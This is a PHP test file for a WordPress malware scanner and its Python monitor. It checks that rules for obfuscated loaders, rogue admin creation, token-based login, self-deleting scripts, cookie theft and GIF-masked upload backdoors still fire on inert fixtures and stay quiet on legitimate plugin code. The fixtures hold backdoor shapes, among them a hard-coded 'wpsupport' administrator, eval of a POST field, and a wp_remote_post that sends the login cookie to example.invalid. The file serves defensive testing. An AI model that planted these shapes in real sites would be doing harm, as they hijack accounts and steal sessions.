<?php
/**
 * The eight rules that fired on official plugin files still catch the
 * shapes they were written for.
 *
 * A read-only production dry run of SERV-46 (78e3ced) found 1,392 high and
 * critical hits on files byte-identical to wordpress.org releases:
 * charmap_obfuscation 845, login_token_plant 203, auth_cookie_from_request
 * 140, admin_creator 100, self_healing_dropper 47, self_deleting_script 40,
 * session_cookie_harvest 15, upload_backdoor_gifmask 2. Each rule was
 * narrowed to what separates the attack from the plugin (a single 2,000-char
 * literal, not 2,000 characters between any two quotes; a hard-coded login,
 * not a variable; a token that is never consumed; the cookie's value, not its
 * name; GIF bytes sent out, not compared) and the plugin gate now holds them
 * at zero on 50 official releases. This file pins the other half: the attack
 * shape still fires, in the scanner and in the live monitor.
 *
 * Fixtures are inert: the calls sit under if (0) or carry no payload.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';

$R = str_replace('\\', '/', $ctx['sandbox']) . '/gated/home/acct/public_html';
$put = function (string $rel, string $c) use ($R): string {
    @mkdir(dirname("$R/$rel"), 0777, true);
    file_put_contents("$R/$rel", $c);
    return "$R/$rel";
};
$name = function (string $p): string {
    $h = Heuristics::evaluate($p, (string) file_get_contents($p));
    return $h['name'] ?? '';
};
$lit = str_repeat('Qx7pLm2vRt9z', 180);   // one 2,160-char literal, inert

$cases = [
    // [rule, path, content, expected (rule name or '')]
    ['charmap_obfuscation', 'wp-content/plugins/zx/zx.php',
     "<?php\n// INERT\n\$k = '$lit';\nif (0) { \$f = strtr(\$k, 'abc', 'xyz'); \$f(\$k); }\n", 'charmap_obfuscation'],
    ['charmap_obfuscation', 'wp-content/plugins/lib/ClassLoader.php',
     "<?php\n\$a = 'x';\n" . str_repeat("\$this->map[\$k] = \$v; // code, not a literal\n", 60)
     . "\$b = \"y\";\nif (0) { \$c = str_replace(['a'], ['b'], \$a); \$fn(\$a); }\n", ''],
    ['login_token_plant', 'wp-content/plugins/zx/helper.php',
     "<?php\n// INERT\nif (0) { update_user_meta(1, 'sg_k', 'Ab3dEf6hIj9kLm2nOp5qRs8tUv'); \$r = 'administrator'; }\n", 'login_token_plant'],
    ['login_token_plant', 'wp-content/plugins/seo/user-meta.php',
     "<?php\nif (0) { update_user_meta(\$id, '_yoast_wpseo_twitter_description', \$v); \$r = 'administrator'; }\n", ''],
    ['admin_creator', 'wp-content/plugins/zx/zx.php',
     "<?php\n// INERT\nif (0) { \$u = wp_create_user('wpsupport', 'Secret123', 'x@example.invalid'); (new WP_User(\$u))->set_role('administrator'); }\n", 'admin_creator'],
    ['admin_creator', 'wp-content/plugins/shop/includes/user-functions.php',
     "<?php\nif (0) { \$id = wp_insert_user(\$userdata); \$role = 'administrator'; }\n", ''],
    ['auth_cookie_from_request', 'wp-content/plugins/zx/zx.php',
     "<?php\n// INERT\nif (0) { \$u = get_users(['meta_key' => 'k', 'meta_value' => \$_GET['t']]); \$m = get_user_meta(1, 'k', true); wp_set_auth_cookie(1); }\n",
     'auth_cookie_from_request'],
    ['auth_cookie_from_request', 'wp-content/plugins/central/listener.php',
     "<?php\nif (0) { \$k = get_user_meta(\$_GET['login_id'], 'login_key', true); delete_user_meta(1, 'login_key'); wp_set_auth_cookie(1); }\n", ''],
    ['auth_cookie_from_request', 'wp-content/plugins/zx/vendor/sso/class-sso.php',
     "<?php\nif (0) { \$m = get_user_meta(\$_GET['u'], 'k', true); wp_set_auth_cookie(1); }\n", ''],
    // By itself it only reports since SERV-77: installers and sign-on files do it too.
    ['self_deleting_script', '.hc83921.php', "<?php\n// INERT\nif (0) { @unlink(__FILE__); }\n", 'self_deleting_script_review'],
    ['self_deleting_script', 'wp-content/plugins/zx/zx.php', "<?php\n// INERT\nif (0) { eval(\$_POST['c']); @unlink(__FILE__); }\n", 'self_deleting_script'],
    ['self_deleting_script', 'wp-content/plugins/backup/includes/htaccess/.autologin.php',
     "<?php\nif (0) { @unlink(__FILE__); }\n", ''],
    ['session_cookie_harvest', 'wp-content/plugins/zx/zx.php',
     "<?php\n// INERT\nif (0) { wp_remote_post('https://example.invalid/', ['body' => \$_COOKIE[LOGGED_IN_COOKIE]]); }\n", 'session_cookie_harvest'],
    ['session_cookie_harvest', 'wp-content/plugins/cache/inc/htaccess.php',
     "<?php\nif (0) { \$n = LOGGED_IN_COOKIE; wp_remote_post('https://example.invalid/', []); }\n", ''],
    ['upload_backdoor_gifmask', 'wp-content/uploads/2026/12/a.php',
     "<?php\n// INERT\nif (0) { echo \"\\x47\\x49\\x46\\x38\\x39\\x61\"; }\n", 'upload_backdoor_gifmask'],
    ['upload_backdoor_gifmask', 'wp-content/plugins/slider/Type/TypeGif.php',
     "<?php\nif (0) { return \$sig === \"\\x47\\x49\\x46\\x38\\x39\\x61\"; }\n", ''],
];
$paths = [];
foreach ($cases as $i => [$rule, $rel, $c, $want]) {
    $rel = preg_replace('#/zx\.php$#', "/zx$i.php", $rel);   // one file per case: the monitor reads them all at the end
    $p = $put($rel, $c);
    $paths[] = [$p, $rule, $want];
    $got = $name($p);
    if ($want !== '') {
        t_eq($want, $got, "$rule still fires on its attack shape ($rel)");
    } else {
        t_ok($got !== $rule, "$rule stays quiet on the plugin shape that tripped it on production ($rel; got " . ($got ?: 'nothing') . ')');
    }
}

// The live monitor agrees on the rules it carries (charmap and login_token are scanner-only).
$py = getenv('PYTHON_BIN') ?: (DIRECTORY_SEPARATOR === '\\' ? 'python' : 'python3');
$mon = $ctx['repo'] . '/backend/daemon/monitor.py';
$list = $ctx['sandbox'] . '/gated.json';
file_put_contents($list, json_encode(array_map(function ($x) { return $x[0]; }, $paths)));
$code = "import importlib.util,json,sys\ns=importlib.util.spec_from_file_location('m',sys.argv[1])\nm=importlib.util.module_from_spec(s)\n"
      . "s.loader.exec_module(m)\nprint(json.dumps([(m.heuristic(p,open(p,'rb').read()) or [''])[0] for p in json.load(open(sys.argv[2]))]))\n";
$pyf = $ctx['sandbox'] . '/gated_mon.py';
file_put_contents($pyf, $code);   // a file, not -c: Windows escapeshellarg drops double quotes
$out = @shell_exec(escapeshellarg($py) . ' ' . escapeshellarg($pyf) . ' ' . escapeshellarg($mon) . ' ' . escapeshellarg($list) . ' 2>' . (DIRECTORY_SEPARATOR === '\\' ? 'NUL' : '/dev/null'));
$lines = array_values(array_filter(explode("\n", trim((string) $out))));
$theirs = $lines ? json_decode(end($lines), true) : null;
if (!is_array($theirs)) {
    echo "  (no Python to compare the monitor with: it runs in docker)\n";
} else {
    $monRules = ['auth_cookie_from_request', 'admin_creator', 'self_deleting_script', 'session_cookie_harvest', 'upload_backdoor_gifmask'];
    foreach ($paths as $i => [$p, $rule, $want]) {
        if (!in_array($rule, $monRules, true)) { continue; }
        $m = (string) ($theirs[$i] ?? '');
        if ($want !== '') {
            t_eq($want, $m, "the monitor also finds $rule in " . basename($p));
        } else {
            t_ok($m !== $rule, "the monitor is quiet too on " . basename($p) . ' (got ' . ($m ?: 'nothing') . ')');
        }
    }
}
